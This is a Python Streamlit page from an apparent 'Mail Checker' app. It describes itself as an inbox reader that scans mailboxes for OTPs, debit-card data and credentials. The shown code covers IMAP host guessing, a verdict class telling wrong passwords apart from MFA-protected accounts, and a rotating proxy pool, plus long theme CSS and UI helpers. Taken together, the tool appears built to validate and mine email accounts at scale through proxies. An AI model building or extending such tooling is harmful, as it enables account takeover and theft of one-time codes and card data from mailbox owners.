# @@FILE pages/3_Mailbox_Reader.py blocks=44 version=v13.86
# @@BLOCK 000 FILE_HEADER deps=-
"""
pages/3_Mailbox_Reader.py — Bobito Mailbox Reader & Portal Hub
=======================================================================
Interactive inbox inspection: bot intelligence, OTP / debit-card / credential
scanning, multi-field search, Telegram + blacklist filtering, and deep IMAP diagnostics.
"""

import streamlit as st
import streamlit.components.v1 as components
import imaplib
# Raise the default 1 MB line limit so large SEARCH responses do not abort.
# A mailbox with tens of thousands of messages can return a SEARCH line longer than 1 MB.
imaplib.IMAP4.maxline = 10_000_000
import hashlib
import glob
import os
import re
import html
import base64
import math
import time
import socket
import ssl as _ssl
import zipfile
import io
import json
import csv
from datetime import datetime
from typing import List, Tuple
from email.header import decode_header
from email import message_from_bytes
# @@END 000 FILE_HEADER


# @@BLOCK 001 PAGE_CONFIG deps=000
st.set_page_config(page_title="Mailbox Reader - Mail Checker", page_icon="📬",
                   layout="wide", initial_sidebar_state="collapsed")

import sys as _sys

_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if _ROOT not in _sys.path:
    _sys.path.insert(0, _ROOT)

import importlib

import auth

# A module cached from before a redeploy keeps the OLD shape. hasattr(), not a
# bare `auth.fit_panel` expression - the bare form is magic-written by Streamlit
# (st.help -> ast.parse) and can raise IndentationError on the `try:`.
if not hasattr(auth, "fit_panel"):
    auth = importlib.reload(auth)

from auth import user_file          # blocks 012, 019 and 032 resolve paths through it
                                    # NB: must stay AFTER the reload above

# v13.48: ledger. page() before the gate, install() before require() and before
# the first widget, so the Unlock box and the Display Fit sliders are wrapped.
# fit_panel() is NOT called here - it renders the Display Fit expanders and
# belongs under the hero (block 027).
#
# FIX AU-1 (v13.49): a module imported before a redeploy stays in sys.modules and
# keeps answering with the OLD shape. audit_log gained page() at 02:25, two hours
# after this process had already imported it at 00:42, so this page died on the
# next line with AttributeError - and install() below never ran, which is why the
# ledger only ever held button presses and never a single slider. Same hasattr +
# reload guard auth and runstate already use; both calls are optional, so a
# reload that also fails degrades to "no ledger" instead of a dead page.
import audit_log as _audit

if not (hasattr(_audit, "page") and hasattr(_audit, "install")):
    try:
        _audit = importlib.reload(_audit)
    except Exception:
        pass
audit_log = _audit

if hasattr(audit_log, "page"):
    audit_log.page("pages/3_Mailbox_Reader.py")

# FIX 5a (v13.53): INSTALL BEFORE require(), exactly as app.py block 007 does.
# require() calls st.stop() while the page is locked, so an install() placed
# after it never runs on a locked page at all - and every widget require()
# builds is then created by an unwrapped function and is invisible to the
# ledger. _path() resolves user_file() at WRITE time, so installing early costs
# nothing on the unlocked prefix.
if hasattr(audit_log, "install"):
    audit_log.install(st, "pages/3_Mailbox_Reader.py")

auth.require(st, "Unlock Mailbox Reader")

# v13.86 FIX PAGE-GATE: THIS WAS THE WORST COPY OF THE NINE. It had no default
# set at all and wrapped everything in `except Exception: pass`, so a missing,
# corrupt or half-written page_settings.json meant the page ran regardless - and
# a page with no default set ran when the file was absent, which is the state a
# fresh clone is in. auth.page_gate() owns the rule now and stops here, before
# the fit seed below, before fit(), and before hosts.py/mailview/ms_oauth are
# imported in blocks 002-003.
auth.page_gate(st, os.path.basename(__file__), "Mailbox Reader")

# DISPLAY FIT MUST BE SEEDED BEFORE auth.fit() BUILDS ITS SLIDERS.
# The full panel restore is in block 013 and cannot move here - it validates the
# scope lists against mb_folders, which block 013 creates. But fit() runs right
# below and creates the two sliders AND computes the CSS from their current
# values, so a restore that lands afterwards is one run too late: you get factory
# size on the first render after a reload, with the restored number sitting in a
# slider that has not taken effect yet. Read only those two ints, only from the
# owner's own file, only when the key is still missing.
#
# v13.86: block 013's _reader_ui_restore() FORCES these same two keys from the
# same file, so the two paths agree by construction - this one exists purely so
# fit() below sees the restored number on the very first run, and the forced
# restore then re-applies the identical value a few blocks later.
try:
    _fit_path = user_file("reader_ui.json")
    if os.path.exists(_fit_path):
        with open(_fit_path, "r", encoding="utf-8") as _fit_f:
            _fit_settings = (json.load(_fit_f) or {}).get("settings") or {}
        if isinstance(_fit_settings, dict):
            for _fk, _flo, _fhi in (("ui_font_size", 12, 22), ("ui_content_scale", 80, 140)):
                if _fk not in st.session_state and _fk in _fit_settings:
                    try:
                        st.session_state[_fk] = max(_flo, min(_fhi, int(_fit_settings[_fk])))
                    except (TypeError, ValueError):
                        pass
except Exception:
    pass

auth.fit(st)                        # CSS only, before the first widget
# @@END 001 PAGE_CONFIG


# @@BLOCK 002 HOSTS_IMPORT deps=001
try:
    from hosts import host_list
except ImportError:
    def host_list(email: str) -> List[str]:
        domain = email.split("@")[-1].lower() if "@" in email else ""
        return [f"imap.{domain}"] if domain else ["imap.gmail.com"]

# v13.52: body renderer. Optional - a failed import degrades to the plain
# text_area, it must never blank the page.
try:
    import mailview
except Exception:
    mailview = None

import inspect

# A redeploy re-executes THIS page and leaves mailview in sys.modules, so the
# import above can hand back the module as it was before the last push. hasattr()
# cannot tell the two apart - both expose render_auto - and the stale one raises
# TypeError on view=/ns=. Reload until the signature is the current one, exactly
# as block 001 does for auth, then re-check it. If the reload also fails the stale
# module is kept and the text_area fallback in block 038 still holds.
#
# v13.86: the parameter list was the ONLY test, so a render_auto written as
# `def render_auto(st, msg, key, mail, **kw)` never listed view/ns and reloaded
# the module on every single run. A **kwargs tail accepts both names without a
# TypeError, which is the only thing the reload guards against - so it counts.
if mailview is not None:
    try:
        _mv_fn = getattr(mailview, "render_auto", None)
        _mv_code = getattr(_mv_fn, "__code__", None)
        _mv_args = ()
        _mv_kwargs = False
        if _mv_code is not None:
            _mv_args = _mv_code.co_varnames[:_mv_code.co_argcount + _mv_code.co_kwonlyargcount]
            _mv_kwargs = bool(_mv_code.co_flags & inspect.CO_VARKEYWORDS)
        if not _mv_kwargs and ("view" not in _mv_args or "ns" not in _mv_args):
            mailview = importlib.reload(mailview)
    except Exception:
        pass
# @@END 002 HOSTS_IMPORT


# @@BLOCK 003 MS_OAUTH_IMPORT deps=001
# --- ms_oauth.py : Microsoft XOAUTH2 (personal accounts) --------------------
try:
    import ms_oauth as _ms_oauth
    _MS_OAUTH_OK = True
    _MS_IMAP_HOSTS = set(_ms_oauth.MS_IMAP_HOSTS)
except Exception:
    _ms_oauth = None
    _MS_OAUTH_OK = False
    _MS_IMAP_HOSTS = {"outlook.office365.com", "imap-mail.outlook.com"}
# @@END 003 MS_OAUTH_IMPORT


# @@BLOCK 004 MSVERDICT_CLASS deps=000
# ============================================================================
# v13.37: a DEFINITIVE Microsoft answer must not be softened into APPASS
# ============================================================================
class MsVerdict(Exception):
    """Raised when Microsoft gave a definitive answer.

    verdict == "WRONG"   -> the password is wrong; stop host-hopping.
    verdict == "APPASS"  -> MFA is on; an app password is required.
    """

    def __init__(self, verdict, detail=""):
        super().__init__(detail or verdict)
        self.verdict = verdict
        self.detail = detail or verdict
# @@END 004 MSVERDICT_CLASS


# @@BLOCK 005 PROVIDER_KNOWLEDGE deps=000
# ============================================================================
# PROVIDER KNOWLEDGE
# ============================================================================
# Host order is owned by hosts.py. This page uses hosts.py host_list() as the
# single source of truth, prioritizing the proven endpoint from kw_proven.json.
# ZERO_ACCESS_PROVIDERS marks domains that have no IMAP at all.

ZERO_ACCESS_PROVIDERS = {
    "proton.me", "protonmail.com", "pm.me",
    "tuta.com", "tutanota.com", "tuta.io",
}

def candidate_hosts(email_addr: str, override_host: str = "") -> List[str]:
    """Ordered, de-duplicated host candidates. Never returns an empty list."""
    email_addr = (email_addr or "").strip()
    domain = email_addr.split("@")[-1].lower() if "@" in email_addr else ""

    ordered: List[str] = []

    def push(h):
        if h and h not in ordered:
            ordered.append(h)

    if override_host and override_host.strip():
        push(override_host.strip())

    # Prioritize the proven endpoint from kw_proven.json
    try:
        _proven_file = user_file("kw_proven.json")
        if os.path.exists(_proven_file):
            with open(_proven_file, "r", encoding="utf-8") as _pf:
                _proven_data = json.load(_pf)
            _p = _proven_data.get(email_addr.lower())
            if _p and _p.get("host") and _p.get("proto") == "imap":
                push(_p["host"])
    except Exception:
        pass

    try:
        for h in (host_list(email_addr) or []):
            push(h)
    except Exception:
        pass

    if domain:
        push(f"imap.{domain}")
        push(f"mail.{domain}")
        push(f"webmail.{domain}")
        push(f"correo.{domain}")
        push(domain)

    return ordered

def username_candidates(email_addr: str) -> List[str]:
    """Full address first, then the bare local part."""
    email_addr = (email_addr or "").strip()
    if not email_addr:
        return [email_addr]
    out = [email_addr]
    if "@" in email_addr:
        local = email_addr.split("@", 1)[0].strip()
        if local and local.lower() != email_addr.lower():
            out.append(local)
    return list(dict.fromkeys(out))
# @@END 005 PROVIDER_KNOWLEDGE


# @@BLOCK 006 THEME_DATA deps=000
# ============================================================================
# SHARED THEME ENGINE
# ============================================================================

_THIS_DIR = os.path.dirname(os.path.abspath(__file__))
APP_DIR = os.path.dirname(_THIS_DIR)                      # repo root

# v13.65: THE THEME FILE WAS THE BARE ONE. theme.json became per-user
# (<hash>_theme.json) at v13.61, so APP_DIR/theme.json no longer exists and this
# page always painted the factory palette - and save_theme() wrote the bare path,
# so a colour change made here was invisible to the checker as well. Block 001
# has already run the gate and imported user_file, so the owner's real path is
# available HERE, at module level, with nothing lazy needed.
THEME_FILE = user_file("theme.json")

THEME_PRESETS = {
    "Aurora":    {"g1": "#667eea", "g2": "#764ba2", "accent": "#8b5cf6", "accent2": "#22d3ee", "bg": "#0b1020", "panel": "#141b30", "text": "#e6ebff"},
    "Neon":      {"g1": "#f72585", "g2": "#7209b7", "accent": "#f72585", "accent2": "#4cc9f0", "bg": "#0a0118", "panel": "#180a2c", "text": "#f5e9ff"},
    "Ocean":     {"g1": "#2193b0", "g2": "#6dd5ed", "accent": "#38bdf8", "accent2": "#22d3ee", "bg": "#04141c", "panel": "#0a2432", "text": "#e0f7ff"},
    "Emerald":   {"g1": "#11998e", "g2": "#38ef7d", "accent": "#34d399", "accent2": "#a3e635", "bg": "#06140f", "panel": "#0e2519", "text": "#e3ffee"},
    "Sunset":    {"g1": "#ff6b6b", "g2": "#f9a826", "accent": "#fb923c", "accent2": "#ffd166", "bg": "#1a0f0a", "panel": "#2b1a11", "text": "#fff3e6"},
    "Crimson":   {"g1": "#eb3349", "g2": "#f45c43", "accent": "#f43f5e", "accent2": "#fb923c", "bg": "#160609", "panel": "#270c13", "text": "#ffe8ec"},
    "Royal":     {"g1": "#243b55", "g2": "#4b6cb7", "accent": "#60a5fa", "accent2": "#c084fc", "bg": "#070b12", "panel": "#111a28", "text": "#e2e8f5"},
    "Gold":      {"g1": "#b8860b", "g2": "#ffd700", "accent": "#fbbf24", "accent2": "#f59e0b", "bg": "#141005", "panel": "#251d0a", "text": "#fff8dc"},
    "Candy":     {"g1": "#ff9a9e", "g2": "#fecfef", "accent": "#fb7185", "accent2": "#f9a8d4", "bg": "#1a1016", "panel": "#2b1a24", "text": "#fff0f6"},
    "Cyber":     {"g1": "#00f5d4", "g2": "#0077b6", "accent": "#00f5d4", "accent2": "#90e0ef", "bg": "#03060d", "panel": "#0a1220", "text": "#dffffb"},
    "Grape":     {"g1": "#8e2de2", "g2": "#4a00e0", "accent": "#a78bfa", "accent2": "#f472b6", "bg": "#0b0418", "panel": "#180a2b", "text": "#f1e8ff"},
    "Daylight":  {"g1": "#6366f1", "g2": "#06b6d4", "accent": "#4f46e5", "accent2": "#0891b2", "bg": "#f1f5f9", "panel": "#ffffff", "text": "#0f172a"},
    "Mono":      {"g1": "#3f3f46", "g2": "#71717a", "accent": "#a1a1aa", "accent2": "#d4d4d8", "bg": "#0a0a0b", "panel": "#19191c", "text": "#f4f4f5"},
}

DEFAULT_PRESET = "Aurora"

def _lum(hex_color: str) -> float:
    try:
        h = str(hex_color).lstrip("#")
        r, g, b = int(h[0:2], 16), int(h[2:4], 16), int(h[4:6], 16)
        return (0.299 * r + 0.587 * g + 0.114 * b) / 255.0
    except Exception:
        return 0.0

def default_theme() -> dict:
    p = THEME_PRESETS[DEFAULT_PRESET]
    return {
        "preset": DEFAULT_PRESET,
        "mode": "Dark",
        "g1": p["g1"], "g2": p["g2"], "accent": p["accent"], "accent2": p["accent2"],
        "bg": p["bg"], "panel": p["panel"], "text": p["text"],
        "radius": 14, "glow": True, "animate": True, "glass": True, "colorize_logs": True,
        "brightness": 100, "contrast": 100,
        "text_weight": 400, "text_sharpness": 0.0,
    }

def _theme_candidates() -> List[str]:
    """The owner's file ONLY.

    v13.65 added the two legacy bare paths as a fallback, and on a deployment
    that still has the committed repo-root theme.json they are not legacy at all
    - they are a SECOND source. `theme.json` is in the repo, so every brand-new
    user's reader painted the repo's committed palette instead of their own
    defaults, and the checker (whose load_theme reads only THEME_FILE) painted
    the defaults over the top. The two pages disagreed on first load and the
    reader looked like it was ignoring the theme.

    Reads and writes now agree on one path, which is also the only path
    save_theme() ever wrote.
    """
    return [THEME_FILE]

def load_theme() -> dict:
    """The owner's theme when it parses, else the defaults."""
    base = default_theme()
    for path in _theme_candidates():
        if not path or not os.path.exists(path):
            continue
        try:
            with open(path, encoding="utf-8") as f:
                data = json.load(f)
            if isinstance(data, dict):
                base.update({k: v for k, v in data.items() if k in base})
                break
        except Exception:
            continue
    return base

def save_theme(th: dict) -> None:
    """Writes back to the OWNER's file so the checker picks the change up too."""
    for path in (_theme_candidates()[:1] or [THEME_FILE]):
        try:
            with open(path, "w", encoding="utf-8") as f:
                json.dump(th, f, indent=2)
            return
        except Exception:
            continue

def is_light(th: dict) -> bool:
    return _lum(th.get("bg", "#000000")) > 0.6
# @@END 006 THEME_DATA


# @@BLOCK 007 THEME_CSS deps=006
def _readable_text(th: dict) -> str:
    """`text`, or white/black when `text` and `bg` are too close to read.

    is_light() only looked at bg, so a dark bg with a dark text colour rendered
    every character in near-black on black. Emoji survived (colour glyphs) and
    the words vanished, which read as "the page hangs / only dark".
    """
    t, b = _lum(th.get("text", "#ffffff")), _lum(th.get("bg", "#000000"))
    if abs(t - b) >= 0.35:
        return th.get("text", "#ffffff")
    return "#0f172a" if b > 0.6 else "#f4f6fb"


def theme_css(th: dict) -> str:
    g1, g2 = th["g1"], th["g2"]
    ac, ac2 = th["accent"], th["accent2"]
    bg, panel, text = th["bg"], th["panel"], _readable_text(th)
    r = int(th.get("radius", 14))
    brightness = max(50, min(150, int(th.get("brightness", 100)))) / 100
    contrast = max(50, min(150, int(th.get("contrast", 100)))) / 100
    text_weight = max(300, min(700, int(th.get("text_weight", 400))))
    text_sharpness = max(0.0, min(0.5, float(th.get("text_sharpness", 0.0))))
    light = is_light(th)
    border = "rgba(15,23,42,0.14)" if light else "rgba(255,255,255,0.10)"
    soft = "rgba(15,23,42,0.05)" if light else "rgba(255,255,255,0.04)"
    dim = "rgba(15,23,42,0.65)" if light else "rgba(230,235,255,0.70)"

    glass_css = "backdrop-filter: blur(6px);" if th.get("glass", True) else ""
    anim_css = ""
    if th.get("animate", True):
        anim_css = """
    .bb-hero { background-size: 240% 240%; animation: bbShift 14s ease infinite; }
    @keyframes bbShift { 0%{background-position:0% 50%} 50%{background-position:100% 50%} 100%{background-position:0% 50%} }
    @media (prefers-reduced-motion: reduce) { .bb-hero { animation: none !important; } }
    """

    return f"""
<style>
    :root {{
        --bb-g1: {g1}; --bb-g2: {g2}; --bb-ac: {ac}; --bb-ac2: {ac2};
        --bb-bg: {bg}; --bb-panel: {panel}; --bb-text: {text}; --bb-r: {r}px;
    }}
    .stApp, [data-testid="stAppViewContainer"], section.main {{ background: {bg} !important; color: {text} !important; }}
    [data-testid="stMainBlockContainer"] {{
        filter: brightness({brightness:.2f}) contrast({contrast:.2f});
        font-weight: {text_weight};
        -webkit-text-stroke-width: {text_sharpness:.2f}px;
        text-rendering: optimizeLegibility;
    }}
    [data-testid="stHeader"] {{ background: transparent !important; }}
    [data-testid="stSidebar"] {{
        background: linear-gradient(180deg, {panel} 0%, {bg} 100%) !important;
        border-right: 1px solid {border};
    }}
    [data-testid="stSidebar"] p,
    [data-testid="stSidebar"] label,
    [data-testid="stSidebar"] .stMarkdown span {{ color: inherit; }}
    h1, h2, h3, h4, h5, h6 {{ color: {text} !important; letter-spacing: .2px; }}
    p, span, label, li, small, strong {{ color: {text}; }}
    hr {{ border-color: {border} !important; }}
    a {{ color: {ac2} !important; }}

    /* ---- TEXT AUTHORITY ---------------------------------------------------
       Streamlit's generated rules beat bare element selectors: a class always
       outranks `p`, `label` and `span`, so captions, widget labels, radio text
       and alert bodies kept the base theme's colour while everything that
       merely inherited looked right. That is the dark-on-dark you see on every
       caption and every label.

       Drive the variables Streamlit reads, then the containers themselves, and
       keep the .bb-hero rules BELOW this section so the white-on-gradient still
       wins the specificity tie. */
    .stApp, [data-testid="stAppViewContainer"], [data-testid="stMain"] {{
        --text-color: {text} !important;
        --background-color: {bg} !important;
        --secondary-background-color: {panel} !important;
        --primary-color: {ac} !important;
    }}
    [data-testid="stCaptionContainer"],
    [data-testid="stCaptionContainer"] p,
    [data-testid="stWidgetLabel"],
    [data-testid="stWidgetLabel"] p,
    [data-testid="stWidgetLabel"] label,
    [data-testid="stMarkdownContainer"] p,
    [data-testid="stMarkdownContainer"] li,
    [data-testid="stMarkdownContainer"] span,
    [data-testid="stAlertContainer"] p,
    [data-testid="stAlertContainer"] div,
    [data-testid="stAlertContainer"] span,
    .stRadio [data-baseweb="radio"] div,
    .stRadio label,
    .stCheckbox label,
    .stToggle label,
    .stSelectbox label,
    .stMultiSelect label,
    .stSlider [data-testid="stTickBar"],
    .stSlider [data-testid="stThumbValue"],
    .stTextInput label,
    .stTextArea label,
    .stNumberInput label {{
        color: {text} !important;
    }}
    /* captions stay a touch quieter than body text without going grey-dark */
    [data-testid="stCaptionContainer"] p {{ opacity: .80; }}

    /* the header carried the light theme's icons: dark on dark. Give it the page
       colour and let its own buttons follow. */
    [data-testid="stHeader"], [data-testid="stToolbar"] {{
        background: {bg} !important;
        color: {text} !important;
    }}
    [data-testid="stHeader"] *, [data-testid="stToolbar"] * {{ color: {text} !important; }}
    [data-testid="stToolbar"] button, [data-testid="stAppDeployButton"] {{
        background: {panel} !important; color: {text} !important;
        border: 1px solid {border} !important;
    }}
    /* ---- END TEXT AUTHORITY ---- */

    .stButton > button, .stDownloadButton > button, .stFormSubmitButton > button {{
        background: {panel} !important; color: {text} !important;
        border: 1px solid {border} !important; border-radius: {r}px !important;
        font-weight: 600; transition: all .16s ease;
    }}
    .stButton > button:hover, .stDownloadButton > button:hover {{
        border-color: {ac} !important; transform: translateY(-1px);
        box-shadow: 0 6px 18px {ac}44;
    }}
    .stButton > button[kind="primary"], .stDownloadButton > button[kind="primary"] {{
        background: linear-gradient(135deg, {g1} 0%, {g2} 100%) !important;
        color: #fff !important; border: none !important;
        box-shadow: 0 8px 22px {g1}66;
    }}
    .stButton > button[kind="primary"]:hover {{ filter: brightness(1.08); }}
    /* a primary button's own label must not be recoloured by the header rule */
    .stButton > button[kind="primary"] *,
    .stDownloadButton > button[kind="primary"] * {{ color: #fff !important; }}

    [data-testid="stMetric"] {{
        background: {panel} !important; border: 1px solid {border};
        border-left: 4px solid {ac}; border-radius: {r}px;
        padding: 14px 16px; {glass_css}
    }}
    [data-testid="stMetricValue"] {{ color: {ac} !important; font-weight: 800 !important; }}
    [data-testid="stMetricLabel"] {{ color: {dim} !important; }}

    .stTabs [data-baseweb="tab-list"] {{ gap: 6px; border-bottom: 1px solid {border}; }}
    .stTabs [data-baseweb="tab"] {{
        background: {panel}; border-radius: {r}px {r}px 0 0;
        color: {text} !important; padding: 8px 16px; font-weight: 600;
    }}
    .stTabs [aria-selected="true"] {{
        background: linear-gradient(135deg, {g1}, {g2}) !important; color: #fff !important;
    }}
    .stTabs [data-baseweb="tab-highlight"] {{ background: {ac} !important; }}

    [data-testid="stExpander"] {{
        border: 1px solid {border} !important; border-radius: {r}px !important;
        background: {soft} !important; overflow: hidden;
    }}
    [data-testid="stExpander"] summary {{ color: {text} !important; font-weight: 600; }}

    input, textarea, select, .stTextInput input, .stTextArea textarea,
    .stNumberInput input, .stSelectbox div[data-baseweb="select"] > div {{
        background: {panel} !important; color: {text} !important;
        border: 1px solid {border} !important; border-radius: 10px !important;
    }}
    [data-baseweb="popover"] div {{ background: {panel} !important; color: {text} !important; }}
    [data-baseweb="tag"] {{ background: {ac}44 !important; color: {text} !important; }}

    .stSlider [data-baseweb="slider"] div[role="slider"] {{ background: {ac} !important; }}
    .stProgress > div > div > div > div {{ background: linear-gradient(90deg, {g1}, {g2}) !important; }}
    [data-baseweb="checkbox"] span, [data-baseweb="toggle"] span {{ border-color: {ac} !important; }}

    code, pre, .stCode, .stCodeBlock, [data-testid="stCodeBlock"] {{
        background: {bg} !important; color: {ac2} !important;
        border: 1px solid {border} !important; border-radius: 10px !important;
    }}
    [data-testid="stDataFrame"] {{ border: 1px solid {border} !important; border-radius: 10px !important; }}

    .bb-hero {{
        background: linear-gradient(135deg, {g1} 0%, {g2} 100%);
        padding: 26px 32px; border-radius: {r}px; margin-bottom: 18px;
        box-shadow: 0 14px 38px {g1}55; border: 1px solid rgba(255,255,255,.10);
    }}
    .bb-hero h1 {{ color: #fff !important; margin: 0; font-size: 1.85rem; font-weight: 800; }}
    .bb-hero p {{ color: rgba(255,255,255,.94) !important; margin: 8px 0 0 0; font-size: .93rem; }}
    .bb-hero .bb-tags {{ margin-top: 12px; }}
    .bb-hero .bb-tag {{
        display: inline-block; padding: 3px 11px; margin: 0 6px 6px 0;
        border-radius: 999px; font-size: .72rem; font-weight: 700;
        background: rgba(255,255,255,.20); color: #fff !important;
        border: 1px solid rgba(255,255,255,.28);
    }}
    .bb-section {{
        display: flex; align-items: center; gap: 12px;
        margin: 22px 0 12px 0; padding: 11px 18px; border-radius: {r}px;
        background: linear-gradient(90deg, {g1}38 0%, {g1}10 45%, transparent 85%);
        border-left: 4px solid {ac};
    }}
    .bb-section .bb-ico {{ font-size: 1.2rem; }}
    .bb-section .bb-t {{ font-weight: 800; font-size: 1.02rem; color: {text}; }}
    .bb-section .bb-s {{ font-size: .76rem; color: {dim}; margin-left: 8px; }}

    .bb-logbox {{
        background: {bg}; border: 1px solid {border}; border-radius: {r}px;
        padding: 10px 12px; font-family: ui-monospace, SFMono-Regular, Menlo, monospace;
        font-size: .78rem; max-height: 360px; overflow-y: auto;
    }}

    .help-box {{
        background: {panel}; border-left: 3px solid {ac};
        padding: 6px 10px; margin: 2px 0 8px 0;
        font-size: .78rem; color: {text}; opacity: .9;
        border-radius: 4px; line-height: 1.35;
    }}

    ::-webkit-scrollbar {{ width: 10px; height: 10px; }}
    ::-webkit-scrollbar-track {{ background: {bg}; }}
    ::-webkit-scrollbar-thumb {{ background: {g1}88; border-radius: 8px; }}
    ::-webkit-scrollbar-thumb:hover {{ background: {ac}; }}

    /* the health-ping frame must not occupy layout */
    iframe[title="st.iframe"], iframe[height="1"], iframe[height="0"] {{
        height: 0 !important; display: block; border: 0 !important;
    }}

    /* ---- v13.39 MOBILE FIT ---- */
    .block-container, [data-testid="stMainBlockContainer"] {{
        padding-top: 1.2rem !important;
        padding-bottom: 2rem !important;
    }}
    @media (max-width: 820px) {{
        .block-container, [data-testid="stMainBlockContainer"] {{
            padding: 0.55rem 0.7rem calc(1.3rem + env(safe-area-inset-bottom)) 0.7rem !important;
            max-width: 100% !important;
        }}
        /* v13.40a: app.py removed this - it fought Streamlit's own header */
        [data-testid="stToolbar"] {{ right: 0.3rem; }}
        [data-testid="stSidebar"] {{ width: 88vw !important; min-width: 88vw !important; }}
        .bb-hero {{ padding: 14px 16px; border-radius: 12px; margin-bottom: 10px; }}
        .bb-hero h1 {{ font-size: 1.18rem; line-height: 1.25; }}
        .bb-hero p {{ font-size: .76rem; line-height: 1.35; }}
        .bb-hero .bb-tag {{ font-size: .61rem; padding: 2px 8px; margin: 0 4px 4px 0; }}
        .bb-section {{ margin: 14px 0 8px 0; padding: 8px 12px; gap: 8px; }}
        .bb-section .bb-t {{ font-size: .9rem; }}
        .bb-section .bb-s {{ display: block; margin: 2px 0 0 0; font-size: .67rem; }}
        /* the reader's .bb-logbox is a fixed 360px box - vh keeps it on-screen */
        .bb-logbox {{ font-size: .67rem; padding: 8px; max-height: 42vh; }}
        .help-box {{ font-size: .7rem; }}
        [data-testid="stMetric"] {{ padding: 8px 10px; }}
        [data-testid="stMetricValue"] {{ font-size: 1.15rem !important; }}
        [data-testid="stMetricLabel"] {{ font-size: .65rem !important; }}
        .stTabs [data-baseweb="tab"] {{ padding: 6px 10px; font-size: .78rem; }}
        .stTabs [data-baseweb="tab-list"] {{ gap: 2px; }}
        h1 {{ font-size: 1.3rem !important; }}
        h2 {{ font-size: 1.12rem !important; }}
        h3 {{ font-size: 1rem !important; }}
        .stButton > button, .stDownloadButton > button {{ padding: .35rem .5rem; font-size: .8rem; }}
        [data-testid="stDataFrame"] {{ font-size: .72rem; }}
        pre, code, .stCode {{ font-size: .68rem !important; }}
        textarea, input {{ font-size: .8rem !important; }}
    }}
    @media (max-width: 420px) {{
        .block-container {{ padding-left: 0.5rem !important; padding-right: 0.5rem !important; }}
        .bb-hero h1 {{ font-size: 1.05rem; }}
        [data-testid="stMetricValue"] {{ font-size: 1rem !important; }}
        [data-testid="stMetricLabel"] {{ font-size: .6rem !important; }}
    }}
    @media (hover: none) {{
        [data-testid="stSidebarCollapsedControl"] {{ top: .3rem; }}
    }}
    /* v13.40: 4-wide action rows and 5-wide metric rows were untappable */
    @media (max-width: 700px) {{
        [data-testid="stHorizontalBlock"] {{ flex-wrap: wrap !important; gap: .35rem !important; }}
        [data-testid="column"] {{ flex: 1 1 46% !important; min-width: 46% !important; }}
        [data-testid="stHorizontalBlock"] > div:nth-child(5) {{ flex: 1 1 46% !important; }}
        .stTextArea textarea {{ min-height: 92px !important; }}
        [data-testid="stMetricValue"] {{ font-size: 1.05rem !important; }}
    }}
    {anim_css}
</style>
"""
# @@END 007 THEME_CSS


# @@BLOCK 008 UI_HELPERS deps=006
def hero(title: str, subtitle: str = "", tags: List[str] = None) -> None:
    tag_html = "".join(f'<span class="bb-tag">{html.escape(t)}</span>' for t in (tags or []))
    st.markdown(
        f'<div class="bb-hero"><h1>{html.escape(title)}</h1>'
        f'<p>{html.escape(subtitle)}</p><div class="bb-tags">{tag_html}</div></div>',
        unsafe_allow_html=True,
    )

def section(icon: str, title: str, subtitle: str = "") -> None:
    sub = f'<span class="bb-s">{html.escape(subtitle)}</span>' if subtitle else ""
    st.markdown(
        f'<div class="bb-section"><span class="bb-ico">{icon}</span>'
        f'<span class="bb-t">{html.escape(title)}</span>{sub}</div>',
        unsafe_allow_html=True,
    )
# @@END 008 UI_HELPERS


# @@BLOCK 009 PROXY_LOADER deps=000
# Dynamic Proxy Auto-Fetch Engine
def load_app_proxies() -> List[dict]:
    """Proxies come from the same files the checker uses. NO hardcoded IP.

    Returns [] when nothing is configured, so every connection goes direct.
    """
    proxy_files = ["proxies.txt", "proxy_pool.txt", "clean_proxies.txt"]
    dynamic_pool = []

    if st.session_state.get("session_proxies"):
        for p in st.session_state.session_proxies:
            if isinstance(p, dict):
                dynamic_pool.append(p)
            elif isinstance(p, str) and p.strip():
                dynamic_pool.append({"proxy": p.strip(), "country": "Dynamic", "region": "Global", "latency": 350})
        if dynamic_pool:
            return dynamic_pool

    for pfile in proxy_files:
        if os.path.exists(pfile):
            try:
                with open(pfile, "r", encoding="utf-8", errors="ignore") as f:
                    for line in f:
                        line_str = line.strip()
                        if not line_str or line_str.startswith("#"):
                            continue
                        parts = [x.strip() for x in line_str.replace(",", "|").split("|") if x.strip()]
                        proxy_addr = parts[0]
                        if ":" in proxy_addr:
                            country = parts[2] if len(parts) > 2 else "unknown"
                            region = parts[3] if len(parts) > 3 else "unknown"
                            latency = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 350
                            dynamic_pool.append({
                                "proxy": proxy_addr,
                                "country": country,
                                "region": region,
                                "latency": latency
                            })
            except Exception as ex:
                try:
                    st.session_state.folder_debug_logs.append(f"Proxy load warning: {ex}")
                except Exception:
                    pass
            if dynamic_pool:
                return dynamic_pool

    return dynamic_pool
# @@END 009 PROXY_LOADER


# @@BLOCK 010 KEEPALIVE_AND_THEME_APPLY deps=007
# v13.40: st.markdown() strips <script>, so a real embed is required to run it.
# v13.47: st.iframe rejects height=0 (validate_height raises on <= 0), so every
# run fell through to the deprecated components.html. A data: URI also loads via
# src, where a root-relative fetch has no app origin to resolve against; a bare
# HTML string goes to srcdoc and keeps the parent origin, which is what makes the
# health fetch work at all.
#
# v13.47b: height=1 still left a ~90px bordered empty frame under the header, so
# the page opened on a blank panel and looked hung. The frame is pinned to zero
# height by the stylesheet (block 007) instead of being trusted to honour 1px.
_PING_HTML = (
    "<script>setInterval(function(){try{fetch('/_stcore/health',{cache:'no-store'});}"
    "catch(e){}},30000);</script>"
)
try:
    st.iframe(_PING_HTML, height=1)
except Exception:
    try:
        components.html(_PING_HTML, height=0)
    except Exception:
        pass

# --- Load shared theme and inject it (must happen before anything renders) ---
THEME = load_theme()
st.markdown(theme_css(THEME), unsafe_allow_html=True)
# @@END 010 KEEPALIVE_AND_THEME_APPLY


# @@BLOCK 011 SIDEBAR_THEME deps=010
# --- Theme control (writes the same file the checker reads) ---
with st.sidebar.expander("🎨 Theme (synced with checker)", expanded=False):
    _names = list(THEME_PRESETS.keys())

    _seed = {
        "rd_preset": THEME.get("preset", DEFAULT_PRESET) if THEME.get("preset", DEFAULT_PRESET) in _names else DEFAULT_PRESET,
        "rd_g1": THEME["g1"], "rd_g2": THEME["g2"],
        "rd_bg": THEME["bg"], "rd_text": THEME["text"],
        "rd_brightness": int(THEME.get("brightness", 100)),
        "rd_contrast": int(THEME.get("contrast", 100)),
        "rd_text_weight": int(THEME.get("text_weight", 400)),
